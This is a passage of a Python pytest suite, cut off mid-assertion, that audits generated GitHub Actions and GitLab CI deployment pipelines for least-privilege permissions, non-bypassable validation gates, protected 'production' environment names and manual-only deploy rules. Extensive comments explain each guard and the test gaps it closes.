    for jname, job in workflow["jobs"].items():
        effective = job["permissions"] if "permissions" in job else expected_perms

        # What THIS job's steps actually demand, derived from `_NEEDS`.
        demanded: dict[str, str] = {}
        for step in (job.get("steps") or []):
            for scope, needed in _demands(step):
                if _rank(needed) > _rank(demanded.get(scope, "none")):
                    demanded[scope] = needed

        # ⛔ The ceiling used to be "never exceed the workflow grant", and that
        # rule contradicted its own message. The message says `apply` is the
        # `environment: production` job and therefore the worst place to widen —
        # a statement about WHICH job, while the check said NO job may widen.
        # The round that introduced it was explicitly trying to permit the
        # least-privilege shape (`pull-requests: write` on `generate` alone) and
        # blocked exactly that instead.
        #
        # It also encoded a rule this platform does not follow: 6 of its own
        # workflows widen at job level in 9 places, and `bench-on-demand.yaml`'s
        # `gate` job is the identical shape (`contents: read` at the top,
        # `pull-requests: write` on the one job that comments).
        #
        # ⚠️ This check exists on the GitHub leg only, and that is NOT the
        # "one of a pair" defect this file keeps finding: GitLab has no
        # job-level `permissions:` concept at all — its jobs carry a
        # project-wide `CI_JOB_TOKEN` whose scope is configured outside the
        # pipeline file. There is nothing on that leg for a mirror of this rule
        # to read.
        #
        # So the ceiling is now the job's OWN demand, unioned with the workflow
        # baseline: a job may hold a scope it can justify by a step that needs
        # it, and nothing more. `apply` runs checkout / kustomize / kubectl and
        # demands no `pull-requests`, so granting it any is still red — which is
        # what the original message was actually reaching for.
        for scope, value in effective.items():
            ceiling = max(
                _rank(expected_perms.get(scope, "none")),
                _rank(demanded.get(scope, "none")),
            )
            assert _rank(value) <= ceiling, (
                f"{label}: job {jname!r} has effective `{scope}: {value}`, but "
                f"the workflow grant is `{scope}: "
                f"{expected_perms.get(scope, 'none')}` and no step in that job "
                f"demands more than `{demanded.get(scope, 'none')}`. A scope no "
                "step uses is a scope that only widens the blast radius — and "
                "`apply` is the `environment: production` job, the worst place "
                "for it."
            )
        for step in (job.get("steps") or []):
            for scope, needed in _demands(step):
                assert _rank(effective.get(scope, "none")) >= _rank(needed), (
                    f"{label}: job {jname!r} runs {step.get('uses')!r}, which "
                    f"needs `{scope}: {needed}`, but its EFFECTIVE grant is "
                    f"`{scope}: {effective.get(scope, 'none')}`.\n"
                    "A job-level `permissions:` block REPLACES the workflow-level "
                    "one rather than merging, so listing fewer scopes drops the "
                    "rest — the step 403s and the customer silently loses its "
                    "output. Grant the scope on the job, or remove the block."
                )
    # ⛔ This equality pins the CURRENT shape, which is not the best one, and
    # saying so here is the point: the `pull-requests: write` scope lives at
    # workflow level, so `apply` — the job carrying `environment: production` —
    # inherits a scope only `generate`'s sticky-comment step needs. The
    # effective-permissions block above already argues that a narrower job-level
    # grant is "strictly better", and then this line makes the better shape RED.
    #
    # Moving the scope onto `generate` is a two-part change, and doing only the
    # first half breaks the build: the `_rank` check above rejects a job block
    # that WIDENS beyond the workflow default, which is exactly what a
    # `generate`-only `pull-requests: write` would be once the workflow level
    # drops to `contents: read`. That rule has already been reworked twice
    # (blanket ban → effective-permissions model), so re-opening it belongs in
    # its own change with its own counterfactuals, not bolted onto this one.
    #
    # Severity for the record: `pull-requests: write` grants no cluster access
    # and `apply` is `workflow_dispatch`-only behind a protected environment, so
    # the excess scope is a least-privilege wart rather than a live hole.
    assert workflow.get("permissions") == expected_perms, (
        f"{label}: permissions are {workflow.get('permissions')!r}, expected "
        f"{expected_perms!r}. If you are moving `pull-requests: write` onto the "
        "`generate` job, read the note above first — the `_rank` narrowing rule "
        "has to change in the same commit or the new shape fails there instead."
    )

    # (2) Every declared knob must reach an EXECUTABLE position.
    unread = _unwired_knobs(workflow)
    assert not unread, (
        f"{label}: declared knob(s) {unread} never reach anything that runs. A "
        "knob wired to nothing is worse than no knob — the operator believes "
        "they changed the run's behaviour and they did not (#1361). Wire it to "
        "a `run:`/`if:`/`with:` (directly, or through an `env:` binding that "
        "some step actually reads), or delete it."
    )

    # (1b) The action set, pinned WITH its versions. Renaming an action exempted
    # it from `_NEEDS`; adding one brought a new API surface with no scope
    # review. Versions are pinned too because `actions/checkout@v1` satisfied a
    # name-only pin on both legs while behaving differently.
    used = sorted(
        str(s["uses"])
        for job in workflow["jobs"].values()
        for s in (job.get("steps") or [])
        if s.get("uses")
    )
    assert used == expected_uses, (
        f"{label}: `uses:` set is {used}, expected {expected_uses}.\n"
        "A new action arrives with an API surface nobody scoped, and a RENAMED "
        "one silently exempts itself from the permissions demand table. Add it "
        "here and to `_NEEDS` together, with the scope it needs."
    )

    # (2b) The trigger's FILTERS, not just its event names.
    triggers_decl = workflow.get(True) or workflow.get("on") or {}
    assert triggers_decl == expected_triggers, (
        f"{label}: `on:` is {triggers_decl!r}, expected "
        f"{expected_triggers!r}.\nEvent names alone do not say whether the "
        "workflow ever fires: a `paths:` that matches nothing, or a `branches:` "
        "naming a branch that does not exist, leaves validate and generate dead "
        "on every PR while `apply` stays a live production deploy."
    )

    # (1c) Every `da-tools <sub> --flag` this workflow runs must be a real flag,
    # and `lint` must keep `--ci`. ⛔ Both properties were added to the CLI leg
    # only. Measured: re-adding `--ci` to the portal preview's validate step left
    # the suite green while the identical edit on the CLI leg goes red; dropping
    # `--ci` from the GitHub lint step left it green while the GitLab one goes
    # red. This
    # helper exists precisely so a new property cannot land on one leg — the two
    # newest properties landed on one leg anyway, so they move in here.
    declared = _da_tools_subcommands()
    lint_seen = False
    for job in workflow["jobs"].values():
        for step in (job.get("steps") or []):
            for argv in _command_argvs(_strip_shell_comments(str(step.get("run", "")))):
                for i, tok in enumerate(argv):
                    if tok not in declared:
                        continue
                    used = {t.split("=")[0] for t in argv[i + 1:] if t.startswith("--")}
                    own = _declared_flags_for(declared, argv, i)
                    unknown = sorted(used - own - _CLI_GLOBAL_FLAGS)
                    assert not unknown, (
                        f"{label}: `da-tools {tok}` is passed {unknown}, which "
                        f"it does not declare (it has {sorted(own)}). "
                        "argparse exits 2 on an unrecognised flag, so the step "
                        "fails every run and `needs:` takes the rest down."
                    )
                    if tok == "lint":
                        lint_seen = True
                        assert "--ci" in argv, (
                            f"{label}: `da-tools lint` without `--ci` ({argv}). "
                            "Without it the deny-list prints ERRORs and exits 0, "
                            "so the job goes green on denied PromQL."
                        )
    # The portal preview is a simplified sample with no lint step; the CLI
    # artifact has one. Each leg DECLARES which it is, so "no lint found" can
    # never quietly mean "the extractor broke".
    assert lint_seen == expects_lint, (
        f"{label}: lint invocation found={lint_seen}, expected={expects_lint}. "
        "If the leg gained or lost its lint step, say so here — otherwise the "
        "`--ci` pin above passes vacuously."
    )

    # (2c) A gate that is allowed to fail is not a gate. GitHub counts a
    # `continue-on-error` job's FAILURE as success when evaluating `needs:`, so
    # one line turns the whole `needs: [validate]` edge this PR pins into
    # decoration and `apply` deploys config that failed schema/routing/policy
    # validation. Measured: `continue-on-error: true` on `validate` left the
    # suite green. The repo already treats this as a check-defeating mechanism for
    # its OWN workflows (tests/dx/test_pr_preflight_checks.py) — that rule had
    # simply never been swept onto the artifacts we generate.
    # ⛔ BOTH levels. GitHub accepts `continue-on-error` on a job AND on each
    # step, and the step form is the more dangerous one: the step is recorded
    # failed while the JOB concludes success, so `needs: [validate]` is satisfied
    # by a `validate` that failed schema/routing/policy. Measured: one line on
    # the validate step left the suite green, zero red.
    # ⛔ The sibling guard already had this derivation
    # (tests/ops/test_nightly_scan_matrix_drift.py, `step.get("continue-on-error",
    # job_coe)`) and only the job half was carried over here — a rule present in
    # one guard file and missing in the other is the most repeated defect in this
    # PR, so it is worth stating that this is the same rule, not a new one.
    for jname, job in workflow["jobs"].items():
        job_coe = job.get("continue-on-error", False)
        assert str(job_coe).lower() == "false", (
            f"{label}: job {jname!r} sets `continue-on-error: {job_coe!r}`. A "
            "failure there is reported as success to every job that `needs:` it, "
            "so the validation gate stops gating and the production deploy runs "
            "on unvalidated config."
        )
        for step in (job.get("steps") or []):
            step_coe = step.get("continue-on-error", job_coe)
            assert str(step_coe).lower() == "false", (
                f"{label}: step {step.get('name', step.get('uses'))!r} in job "
                f"{jname!r} sets `continue-on-error: {step_coe!r}`. The step is "
                "recorded as failed but the JOB still concludes success, so "
                "every `needs:` edge downstream is satisfied by a job whose work "
                "did not succeed."
            )

    # (3) The deploy job must still NAME its environment. Three separate pieces
    # of reasoning in this file rest on `apply` carrying `environment:
    # production`, and the GitLab side asserts its equivalent — this side did
    # not, and deleting the key from all three deploy branches left the suite green.
    # It is also the only mitigation currently available for the stated
    # boundary that GitHub's `apply` is dispatchable from an unmerged branch:
    # an environment carries required reviewers and deployment branch policies.
    # ⛔ Both spellings. GitHub's `environment:` may be a string OR a mapping
    # (`{name: production, url: …}`), and the GitLab twin already handled the
    # mapping form while this leg compared a raw string — so the idiomatic edit
    # that adds a deployment URL would red with a message claiming the
    # environment was RENAMED. One-leg-of-a-pair again, in the direction of a
    # false red rather than a miss, but a misleading message is its own defect.
    apply_env = (workflow["jobs"].get("apply") or {}).get("environment")
    if isinstance(apply_env, dict):
        apply_env = apply_env.get("name")
    # ⛔ The NAME, not just its presence. GitHub's environment protection rules
    # (required reviewers, deployment branch policy) are bound to the name, and
    # this file's own stated boundary — that `apply` is gated on the EVENT and
    # not on the ref — names those protections as the only mitigation. Renaming
    # the environment silently decouples every rule attached to it, and
    # `assert apply_env` could not tell. Measured: renaming it in all six deploy
    # branches left the suite green. A boundary must not rest on an unenforced fact.
    # One assertion, not two: an earlier version kept a follow-up `assert
    # apply_env` AFTER this equality, so it could never fail and its message —
    # the one explaining why the environment is load-bearing — was unreachable.
    # The explanation belongs in the message that can actually fire.
    assert apply_env == "production", (
        f"{label}: the `apply` job's environment is {apply_env!r}, not "
        "'production' (absent reads as None).\nThat key is load-bearing: the "
        "job is gated on the workflow_dispatch EVENT and not on the ref, so its "
        "required reviewers / deployment branch policy are the only thing "
        "standing between a dispatch from an unmerged branch and the customer's "
        "cluster — and GitHub attaches those rules to the NAME, so a rename "
        "detaches them as surely as a deletion."
    )


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_github_permissions_grant_what_the_steps_actually_need(
    generated, ci, deploy
) -> None:
    """⛔ The `permissions:` VALUE, not just the key.

    `_EXPECTED_GH_TOP_LEVEL` pins that a `permissions:` block exists. That is
    only half a contract, and the missing half is the load-bearing one: dropping
    `pull-requests: write` and keeping `permissions: {contents: read}` left the
    key set identical and the whole suite green, while shipping back exactly the
    403 the block was added to prevent.

    The grant is checked TOGETHER with the step that needs it, so the two cannot
    drift apart: if the PR-comment step is ever removed, this test fails and
    asks for the scope to be re-derived rather than silently blessing a
    write scope nothing uses.
    """
    workflow = load_workflow(generated[(ci, deploy)] / _GH_WORKFLOW)
    steps = [s for job in workflow["jobs"].values() for s in (job.get("steps") or [])]
    commenters = [s for s in steps if "sticky-pull-request-comment" in str(s.get("uses", ""))]
    assert commenters, (
        "no PR-comment step in the generated workflow — the `pull-requests: "
        "write` grant below would then be a scope nothing uses. Re-derive the "
        "permissions block against whatever replaced it."
    )
    # The CLI artifact additionally needs `pull-requests: write`, because unlike
    # the portal preview it really does post a sticky PR comment. (That grant
    # cannot help a FORK PR — GitHub hard-locks that token to read-only
    # regardless of this block.)
    _assert_github_deploy_contract(
        workflow,
        f"CLI artifact (--ci {ci} --deploy {deploy})",
        # Workflow-level baseline only. `pull-requests: write` now lives on the
        # `generate` job, where the ceiling rule justifies it from that job's
        # own sticky-comment step — see the note beside that check.
        {"contents": "read"},
        _cli_gh_triggers(deploy),
        _cli_gh_uses(deploy),
        expects_lint=True,
    )


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_every_declared_workflow_input_is_read_by_something(
    generated, ci, deploy
) -> None:
    """A declared knob that nothing reads is a lie told to the customer.

    #1361 was exactly this: `workflow_dispatch.inputs.dry_run` existed, looked
    like a safety switch, and no step referenced it — an operator ticking it got
    a real apply. Removing it fixed the instance; this asserts the CLASS, so the
    next dead input reds instead of shipping.

    Derived rather than enumerated: the check is "every declared input name is
    referenced from the executable surface", not "the input list equals []" — a
    future input that IS wired stays legal without editing this test. The
    The executable surface is every job's `if:` and every step's
    `if:`/`run:`/`with:` — NOT the `env:` blocks, which are bindings rather than
    reads (counting them as reads is the false negative `_unwired_knobs`
    documents). A binding is followed one hop, at its own visibility: workflow
    `env:` everywhere, a job's `env:` inside that job, a step's `env:` inside
    that step. Comments are excluded on purpose, and names match as whole tokens
    so a short input cannot ride on a longer one.
    """
    text = (generated[(ci, deploy)] / _GH_WORKFLOW).read_text(encoding="utf-8")
    workflow = yaml.safe_load(text)
    # `on:` parses to the boolean True under YAML 1.1, hence the `True` key.
    triggers = workflow.get(True) or workflow.get("on") or {}
    dispatch = triggers.get("workflow_dispatch") or {}
    declared = set((dispatch.get("inputs") or {}))

    # ⛔ Searched in the STEPS, not in the file's text. `f"inputs.{name}" not in
    # text` was the first form and it is satisfied by a comment — this generator
    # emits large comment blocks into its output, so measured: restoring the
    # #1361 input plus one line `# TODO: wire inputs.dry_run into the apply
    # steps` left the suite green with the defect fully back. The subject
    # of "does anything READ this" is the executable surface, never the prose
    # next to it. (Same class as the run:/prose confusion fixed in the nightly
    # scan guard — a class fixed in one file has to be swept in the others.)
    # ⛔ ONE implementation, shared with `_assert_github_deploy_contract`. This
    # test used to carry its own copy of the reachability logic, which is the
    # two-legs problem in miniature: the copies drift, and the weaker one is the
    # one that keeps passing.
    unread = [k for k in _unwired_knobs(workflow) if k.startswith("inputs.")]
    assert not unread, (
        f"workflow_dispatch declares input(s) {unread} that no step reads "
        "(searched as a whole token in the executable surface — every job's "
        "`if:` and every step's `if:`/`run:`/`with:` — plus ONE hop through an "
        "`env:` binding at its own visibility. `env:` blocks are bindings, not "
        "reads: binding a knob to a variable nothing reads is not wiring.)\n"
        "A knob wired to nothing is worse than no knob: the operator believes "
        "they changed the run's behaviour and they did not — #1361 shipped a "
        "`dry_run` that did exactly this. Wire it, or delete it."
    )


@pytest.mark.parametrize("ci,deploy", GL_COMBOS)
def test_gitlab_deploy_jobs_are_not_offered_on_every_pipeline(
    generated, ci, deploy
) -> None:
    """⛔ A production-deploy job must not be reachable from arbitrary pipelines.

    This is #1356's mirror image on the other CI. #1356 was an ``apply`` that
    could never run; this is an ``apply`` that can ALWAYS run — and the shipped
    GitLab pipeline had it: a bare ``rules: - when: manual``, while every other
    job in the same file carried a real condition (``changes:`` on the validate
    jobs, ``if: $CI_PIPELINE_SOURCE == "merge_request_event"`` on generate).

    The rule being applied is GitLab's own, not a list of bad spellings: a
    ``rules:`` entry with no ``if:``/``changes:``/``exists:`` matches EVERY
    pipeline. So a job holding ``environment: production`` plus cluster-write
    credentials rendered a play button on every push and every merge request —
    including one opened by any Developer-role contributor, against code that
    was never merged and whose own validate jobs never even ran (their
    ``changes:`` filter would not have matched).

    Two properties, because each fails on its own:
      1. no unconditional rule entry on a job that declares an environment;
      2. the condition actually constrains the BRANCH. A rule conditioned only
         on, say, ``$CI_PIPELINE_SOURCE`` satisfies (1) while still offering the
         button on every merge request.
    """
    path = generated[(ci, deploy)] / _GL_PIPELINE
    pipeline = yaml.safe_load(path.read_text(encoding="utf-8"))
    jobs = _gitlab_jobs(pipeline)

    # ⛔ Floor first. This pin is consumed by a `for … in .items()` loop, which
    # is the one exact-pin shape in this file that RETIRES SILENTLY: every other
    # one is an `==` or `in` and reds when emptied, but emptying this dict left
    # the suite green. The rules it pins are load-bearing (a `when: never` on
    # validate-config is caught by nothing else), so it gets the same floor the
    # counter-example corpora got.
    #
    # ⚠️ The floor is DERIVED, not a literal. It used to be `>= 3`, which was
    # simply the job count of the day; when #1358 removed `generate-routes`
    # the correct pin and the stale literal became indistinguishable, and the
    # tempting repair is to edit 3 to 2 — which re-creates the same trap one
    # job later. Deriving it from `_EXPECTED_GL_JOBS` means the floor tracks
    # the pipeline: every non-deploy job must have its gate pinned, whatever
    # that set becomes.
    expected_gl_job_rules = _expected_gl_job_rules(deploy)
    _non_deploy = _expected_gl_jobs(deploy) - _expected_gl_deploy_jobs(deploy)
    assert set(expected_gl_job_rules) == _non_deploy, (
        f"_expected_gl_job_rules({deploy!r}) pins "
        f"{sorted(expected_gl_job_rules)} but the "
        f"non-deploy jobs are {sorted(_non_deploy)} — emptying or shrinking it "
        "makes the loop below a no-op that still reports green. A `when: never` "
        "on validate-config is caught by nothing else."
    )
    assert _non_deploy, (
        "_EXPECTED_GL_JOBS contains no non-deploy job, so the loop below "
        "describes nothing."
    )
    assert set(expected_gl_job_rules) <= _expected_gl_jobs(deploy), (
        "_expected_gl_job_rules names jobs that are not in _expected_gl_jobs: "
        f"{sorted(set(expected_gl_job_rules) - _expected_gl_jobs(deploy))}"
    )
    # ⛔ Same rule as the GitHub leg's `continue-on-error` ban, with NO
    # exemptions — the two legs must reach the same verdict on the same input.
    #
    # ⚠️ An earlier version of this exempted `lint-custom-rules` and justified it
    # as "custom rule-packs are advisory by design". That justification was
    # invented here: the generator carried `allow_failure: true` with no comment,
    # and nothing anywhere recorded a decision. Checked against the actual tool
    # instead of the assumption: `da-tools lint --ci` exits non-zero on ERROR
    # only, its ERRORs are the governance deny-list on tenant-authored PromQL
    # (denied functions/patterns, missing required labels), WARN-level naming
    # nits never affect the exit code — and this platform gates ITSELF on that
    # same script in ci.yml and validate.yaml with `--ci` and no exemption. The
    # exemption was weaker than the tool's own severity call and weaker than what
    # we hold ourselves to, so it is gone rather than documented.
    expected_top = _EXPECTED_GL_TOP_LEVEL | _expected_gl_jobs(deploy)
    assert set(pipeline) == expected_top, (
        f"GitLab top-level keys are {sorted(map(str, pipeline))}, expected "
        f"{sorted(expected_top)}.\nA new GLOBAL key is invisible to "
        "every other assertion here — `include:` pulls third-party CI config "
        "into a pipeline that holds cluster-write credentials, and `default:` "
        "injects into every job including `apply`. Both are valid per the "
        "schema, so this equality is the only thing that can see them."
    )

    # ⛔ Every job's image, not just the deploy stage's. The GitHub leg pins its
    # whole `uses:` set with versions; here only `apply`'s image was pinned
    # (test_init_project.py), so swapping `validate-config`'s
    # `image: $DA_TOOLS_IMAGE` for `alpine:3.20` left the suite green — the
    # validation
    # stage would then run without the tool it exists to run.
    for jname, job in jobs.items():
        image = job.get("image")
        image = image.get("name") if isinstance(image, dict) else image
        # ⛔ …and the variable must EXIST. `startswith("$")` alone accepted
        # `$DA_TOOLS_IMAGE_TYPO` (suite green, schema happy) — GitLab expands an
        # undefined variable to empty, so the job stops running the tool it
        # exists to run. Presence of a sigil is not a reference.
        assert str(image).lstrip("$").strip("{}") in (pipeline.get("variables") or {}), (
            f"job {jname!r} runs image {image!r}, which names no declared "
            f"variable (have {sorted(pipeline.get('variables') or {})}). "
            "GitLab expands an undefined variable to the empty string."
        )
        assert str(image).startswith("$"), (
            f"job {jname!r} runs image {image!r}, which is not one of the "
            "pipeline's `variables:`. Every image here is meant to come from a "
            "variable the customer can override in one place; a literal pins "
            "them to whatever this generator happened to emit."
        )

    # ⛔ Floor. Every sibling collection in this file got one for this exact
    # shape (`_NEEDS`, `_EXPECTED_GL_JOB_RULES`, `_UNSUPPORTED_IFS`,
    # `_BYPASSES`, `DEPLOY_CHOICES`) — this one was missed. Measured: emptying
    # it while moving all three `apply` jobs into `stage: validate` left
    # the suite green, i.e. the production play button in stage 1 with no red.
    assert set(_EXPECTED_GL_JOB_STAGES) >= _expected_gl_jobs(deploy), (
        f"_EXPECTED_GL_JOB_STAGES covers {sorted(_EXPECTED_GL_JOB_STAGES)}, "
        f"but the job set is {sorted(_expected_gl_jobs(deploy))} — every job needs a "
        "pinned stage, or the loop below silently skips it."
    )
    for jname in sorted(_expected_gl_jobs(deploy)):
        want_stage = _EXPECTED_GL_JOB_STAGES[jname]
        assert jobs[jname].get("stage") == want_stage, (
            f"job {jname!r} runs in stage {jobs[jname].get('stage')!r}, expected "
            f"{want_stage!r}. Stage ORDER is pinned below, but order alone does "
            "nothing if a job is assigned to a different stage — moving `apply` "
            "into `validate` puts the production deploy button in stage 1."
        )

    # ⛔ GitLab's SECOND level: `allow_failure` is legal inside a `rules:` entry
    # and overrides the job-level value. Banning only the job level is the same
    # one-level-of-two gap the GitHub leg had for `continue-on-error` — measured:
    # `allow_failure: true` on `apply`'s rule entry left the suite green. (The
    # three
    # validation jobs are incidentally covered by the exact rules pin, so the
    # hole landed exactly on the deploy job.)
    for jname, job in jobs.items():
        for entry in (job.get("rules") or []):
            if not isinstance(entry, dict):
                continue
            assert str(entry.get("allow_failure", "false")).lower() == "false", (
                f"job {jname!r} has a rules entry with `allow_failure: "
                f"{entry.get('allow_failure')!r}`. A rule-level value overrides "
                "the job, so the gate stops gating while the job block still "
                "looks strict."
            )

    for jname, job in jobs.items():
        assert str(job.get("allow_failure", "false")).lower() == "false", (
            f"job {jname!r} sets `allow_failure: {job.get('allow_failure')!r}`. "
            "A stage that is allowed to fail does not gate anything, and stage "
            "order is the only thing putting this before the production deploy. "
            "The GitHub artifact runs the same checks with no exemption — an "
            "exemption here makes the two legs disagree about the same input."
        )

    for jname, expected_rules in expected_gl_job_rules.items():
        assert jobs[jname].get("rules") == expected_rules, (
            f"job {jname!r} rules are {jobs[jname].get('rules')!r}, expected "
            f"{expected_rules!r}. These are the gates that decide whether the "
            "customer's validation jobs are created at all; a rule that matches "
            "nothing (or `when: never`) leaves the pipeline with only `apply` — "
            "a manual production deploy with nothing having validated anything. "
            "This file's stated boundaries also reason FROM these rules, so a "
            "change here has to be argued, not absorbed."
        )

    # ⛔ The dead-knob property, on THIS leg too. It was enforced for the GitHub
    # artifact only, and the GitLab one shipped the identical defect at the same
    # time: `variables: MONITORING_NS` declared in all three deploy branches
    # while every script hardcoded `-n monitoring`. Measured: reverting the
    # GitHub side to hardcoded literals goes red; the same defect on this
    # side red nothing, because nothing looked. A property enforced on one leg
    # of a pair is the shape that has produced the most defects in this file.
    # ⛔ Shell comments stripped, and EVERY place GitLab lets a variable be read.
    # Two separate holes were measured here: a `script:` line that only mentions
    # `$MONITORING_NS` inside a `# TODO:` comment made the whole guard pass
    # (suite green, zero failed) with the dead variable still shipping; and the
    # surface omitted `before_script`, `after_script`, `environment:`,
    # `artifacts:`, job-level `variables:` and variable-to-variable
    # interpolation, so a genuinely-read variable would have been reported dead.
    # One is a false negative and the other a false positive — the same list
    # fixes both, which is why the surface is enumerated from GitLab's schema
    # rather than from the two places this generator happens to use today.
    _READ_KEYS = (
        "image", "rules", "script", "before_script", "after_script",
        "environment", "artifacts", "variables", "needs", "cache",
    )
    # ⛔ Strip BEFORE `str()`, one scalar at a time. Stripping the repr of a list
    # is a complete no-op: `str(["a # b"])` wraps every element in Python quotes,
    # so the comment-stripper's quote tracker never leaves the quoted state and
    # no `#` is ever seen as a comment. Measured on the shipped pipeline:
    # `_strip_shell_comments(str(script)) == str(script)`. The previous version
    # of this block added the stripper and claimed the false negative was closed;
    # it was not — a `- |` block whose only mention of `$MONITORING_NS` was a
    # `# TODO:` line still passed every test. Flattening to scalars first is the
    # difference between calling the helper and using it.
    def _flat(value) -> list[str]:
        if isinstance(value, str):
            return [value]
        if isinstance(value, list):
            return [s for v in value for s in _flat(v)]
        if isinstance(value, dict):
            return [s for v in value.values() for s in _flat(v)]
        return [] if value is None else [str(value)]

    scalars: list[str] = _flat(pipeline.get("default")) + _flat(pipeline.get("workflow"))
    for j in jobs.values():
        for k in _READ_KEYS:
            scalars.extend(_flat(j.get(k)))
    # A variable may also be read by another variable's value.
    scalars.extend(_flat(pipeline.get("variables")))
    read_surface = "\n".join(_strip_shell_comments(s) for s in scalars)
    # ⛔ `--ci` on the lint invocation is LOAD-BEARING and was unpinned. The whole
    # argument for removing `allow_failure` is "`da-tools lint --ci` exits
    # non-zero on ERROR only" — drop the flag and the command reports violations
    # and exits 0, so the job passes and the deny-list stops gating. Measured:
    # dropping it left the suite green. A guard whose justification rests on a flag
    # must pin that flag. (`validate-config` is the mirror case and needs the
    # OPPOSITE: it declares no `--ci` and exits non-zero on failure by default —
    # see the CLI-flag guard, which now catches passing one that does not exist.)
    lint_argvs = [
        a for j in jobs.values() for s in (j.get("script") or [])
        for a in _command_argvs(_strip_shell_comments(str(s)))
        if "lint" in a
    ]
    assert lint_argvs, "no `da-tools lint` invocation found in the pipeline"
    for argv in lint_argvs:
        assert "--ci" in argv, (
            f"`da-tools lint` is invoked without `--ci`: {argv}. Without it the "
            "command prints deny-list ERRORs and exits 0, so the job goes green "
            "and the governance gate this pipeline relies on stops gating."
        )

    dead_vars = sorted(
        k for k in (pipeline.get("variables") or {})
        if not re.search(rf"\$\{{?{re.escape(str(k))}(?![\w-])", read_surface)
    )
    assert not dead_vars, (
        f"the `--deploy {deploy}` pipeline declares variable(s) {dead_vars} "
        "that no job's `image:`, `rules:` or `script:` reads. A customer edits "
        "the one namespace-looking name in the file and nothing changes — the "
        "#1361 class, in `variables:`. Wire it, or declare it only in the "
        "branches whose scripts use it."
    )

    deploying = {n: b for n, b in jobs.items() if "environment" in b}
    assert deploying, (
        f"no job in the `--deploy {deploy}` pipeline declares an `environment:` "
        "— either the deploy stage vanished or it stopped naming its target, "
        "and this guard would grade nothing. Point it at the new shape."
    )

    # ⛔ Stage ORDER, not just membership. `apply` carries no `needs:`, so stage
    # order is the ONLY thing sequencing it after validation — and this file's
    # boundary paragraph reasons from exactly that. Membership was asserted;
    # sequence was not. Measured: reordering to `[apply, validate, generate]`
    # left the suite green, and the manual play button then sits in stage 1, where an
    # operator can deploy before `validate-config` has run at all.
    # `generate` sits between them again (issue 1444). Its only job is
    # merge-request-only and `apply` is default-branch-only, so they never
    # share a pipeline; what this assertion protects is that `validate` still
    # precedes `apply`.
    assert pipeline.get("stages") == ["validate", "generate", "apply"], (
        f"`stages:` is {pipeline.get('stages')!r}, expected "
        "['validate', 'generate', 'apply']. "
        "The deploy job carries no `needs:`, so this order is the only thing "
        "putting validation before deployment. A boundary stated in prose must "
        "not rest on an unenforced fact."
    )

    # ⛔ The environment NAME, same as the GitHub leg — and the reason is if
    # anything stronger here: GitLab binds protected environments (deployment
    # approvals, who may deploy) and environment-scoped CI/CD variables — where
    # the customer puts KUBE_CONFIG — to the NAME. Renaming detaches both while
    # every other assertion still passes. The GitHub twin was pinned with an
    # explicit argument for why names matter; this leg was left selecting on
    # mere presence, which is the same one-leg-of-a-pair gap again.
    for name, body in deploying.items():
        env_name = body["environment"]
        if isinstance(env_name, dict):
            env_name = env_name.get("name")
        assert env_name == "production", (
            f"job {name!r} deploys to environment {env_name!r}, not "
            "'production'. GitLab attaches protected-environment approvals and "
            "environment-scoped variables (the customer's cluster credentials) "
            "to that name, so a rename detaches both silently."
        )

    for name, body in deploying.items():
        env = body["environment"]
        rules = body.get("rules")
        assert rules, (
            f"job {name!r} deploys to {env!r} but declares no `rules:` at all — "
            "GitLab then adds it to every pipeline unconditionally."
        )
        # ⛔ EVERY entry, one at a time. GitLab `rules:` are OR-ed and
        # first-match-wins, so the safety property is universally quantified:
        # ONE compliant entry does not redeem the others, it just sits beside
        # them. The first version of this check flattened all entries into a
        # single string (`" ".join(...)`) before looking for CI_DEFAULT_BRANCH,
        # which turned a for-all into an exists — measured: adding
        # `- if: $CI_PIPELINE_SOURCE == "merge_request_event"` / `when: manual`
        # beside the branch rule left the suite green while restoring the
        # every-merge-request deploy button this test exists to prevent.
        for entry in rules:
            assert isinstance(entry, dict), (
                f"job {name!r} has a non-mapping rules entry {entry!r}; this "
                "guard reads `if:`/`when:` per entry and cannot grade that"
            )
            assert _GITLAB_RULE_CONDITIONS & set(entry), (
                f"job {name!r} deploys to {env!r} and has rule entry {entry!r} "
                "with no `if:`/`changes:`/`exists:`. Such an entry matches "
                "EVERY pipeline, so this is a production-deploy button on every "
                "push and every merge request. (GitHub sibling: "
                "workflow_dispatch-only; here: "
                "`if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH`.)"
            )
            # ⛔ EXACT expression, allowlisted — not "does the string mention
            # CI_DEFAULT_BRANCH". Substring matching on an expression grades the
            # variable's PRESENCE, never its MEANING, and both ways of widening
            # survive it. Measured, each against a green baseline:
            #   `$CI_COMMIT_BRANCH != $CI_DEFAULT_BRANCH`   -> still green
            #   `... == ... || $CI_PIPELINE_SOURCE == "merge_request_event"`
            #                                               -> still green
            # The first inverts the guard (deploy from every branch EXCEPT main);
            # the second re-opens every merge request. Note the second is the
            # same widening the per-entry loop above already catches when it is
            # written as a separate entry (control: red) — moving it inside
            # one entry's expression walked straight past. Fixing the aggregation
            # across entries and leaving it inside an entry is the identical
            # mistake one level down, which is why this is now an equality
            # against a set of expressions whose meaning has been argued.
            cond = str(entry.get("if", "")).strip()
            assert cond in _GITLAB_DEPLOY_CONDITIONS, (
                f"job {name!r} deploys to {env!r} with rule condition {cond!r}, "
                f"which is not one this guard has agreed to: "
                f"{sorted(_GITLAB_DEPLOY_CONDITIONS)}.\n"
                "This is deliberately an equality: `!=`, `||`, and anything else "
                "that changes what the expression MEANS all contain the right "
                "variable name. If a new condition is genuinely correct, add it "
                "to _GITLAB_DEPLOY_CONDITIONS with the reasoning — do not relax "
                "this into a substring test."
            )
            # `when:` matters as much as `if:`. Dropping `when: manual` (a
            # plausible "make CD automatic" edit) makes this fire on every push
            # to the default branch — `kubectl apply` + `rollout restart` into
            # production with no human in the loop — while the GitHub sibling
            # still demands an explicit workflow_dispatch. Alignment means both
            # halves: which branch, AND that a person presses it.
            # #4477: a deploy job may instead run after a MANUAL deploy job it
            # `needs:` — `--deploy helm`'s `apply` (helm) follows
            # `apply-shards` (kubectl), so the person presses once. Derived from
            # the gate job's own rules, not from a name: the gate must itself
            # pass this loop's manual check.
            gates = [n for n in _needs_of(body)
                     if n in deploying and n != name
                     and all(isinstance(e, dict) and e.get("when") == "manual"
                             for e in (deploying[n].get("rules") or [None]))]
            assert entry.get("when") == "manual" or (
                entry.get("when") in (None, "on_success") and gates), (
